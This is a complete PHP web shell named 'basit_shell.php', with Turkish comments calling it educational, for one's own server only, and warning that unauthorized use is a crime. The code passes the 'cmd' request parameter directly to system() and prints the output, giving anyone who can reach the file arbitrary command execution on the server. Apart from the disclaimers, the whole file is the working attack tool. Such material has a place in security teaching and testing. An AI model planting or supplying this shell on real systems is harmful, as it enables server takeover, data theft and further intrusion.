# basit_shell.php
# Eğitim Amaçlı Basit PHP Web Shell (Yetkisiz kullanım suçtur)

<?php
// Bu dosya sadece eğitim ve kendi sunucunuzda test amaçlıdır.
// Yetkisiz sunucularda kullanmak yasalara aykırıdır.

if (isset($_REQUEST['cmd'])) {
    $cmd = ($_REQUEST['cmd']);
    echo "<pre>";
    system($cmd);
    echo "</pre>";
    die;
} else {
    echo "Kullanım: ?cmd=komut";
}
?>